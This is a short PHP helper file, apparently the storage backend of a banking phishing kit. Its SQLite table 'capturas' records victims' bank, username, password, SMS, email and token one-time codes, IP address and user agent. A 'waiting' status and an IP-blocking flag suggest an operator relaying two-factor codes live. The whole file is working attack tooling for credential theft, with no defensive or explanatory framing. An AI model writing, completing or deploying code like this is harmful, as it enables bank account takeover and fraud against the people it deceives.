<?php
function db(){
  $dir = __DIR__ . '/datos';
  if(!is_dir($dir)) @mkdir($dir, 0777, true);
  $pdo = new PDO('sqlite:' . $dir . '/capturas.db');
  $pdo->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
  $pdo->exec("CREATE TABLE IF NOT EXISTS capturas (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    sid TEXT UNIQUE,
    banca INTEGER DEFAULT 1,
    cliente TEXT,
    username TEXT,
    password TEXT,
    metodo TEXT,
    code TEXT,
    code_sms TEXT,
    code_correo TEXT,
    code_token TEXT,
    status TEXT DEFAULT 'esperando',
    ip_address TEXT,
    ua TEXT,
    created_at TEXT,
    ts INTEGER DEFAULT 0,
    visto INTEGER DEFAULT 0,
    is_ip_blocked INTEGER DEFAULT 0
  )");
  foreach(['code_sms','code_correo','code_token','ts','visto','is_ip_blocked'] as $c){
    try{ $pdo->exec("ALTER TABLE capturas ADD COLUMN $c TEXT"); }catch(Throwable $e){}
  }
  return $pdo;
}

function sid_actual(){
  if(!empty($_COOKIE['fsid'])) return preg_replace('/[^a-zA-Z0-9]/','',$_COOKIE['fsid']);
  $s = bin2hex(random_bytes(8));
  setcookie('fsid', $s, time()+86400*3, '/');
  $_COOKIE['fsid'] = $s;
  return $s;
}

function fila($sid){
  $st = db()->prepare("SELECT * FROM capturas WHERE sid = ?");
  $st->execute([$sid]);
  return $st->fetch(PDO::FETCH_ASSOC);
}

function crear($sid){
  $st = db()->prepare("INSERT OR IGNORE INTO capturas (sid, ip_address, ua, created_at, ts, visto, status) VALUES (?,?,?,?,?,?,?)");
  $st->execute([$sid, $_SERVER['REMOTE_ADDR'] ?? '', substr($_SERVER['HTTP_USER_AGENT'] ?? '',0,255), date('H:i:s'), time(), time(), 'esperando']);
}

function guardar($sid, $campos){
  $campos['visto'] = time();
  $sets = implode(', ', array_map(fn($k) => "$k = ?", array_keys($campos)));
  $st = db()->prepare("UPDATE capturas SET $sets WHERE sid = ?");
  $st->execute(array_merge(array_values($campos), [$sid]));
}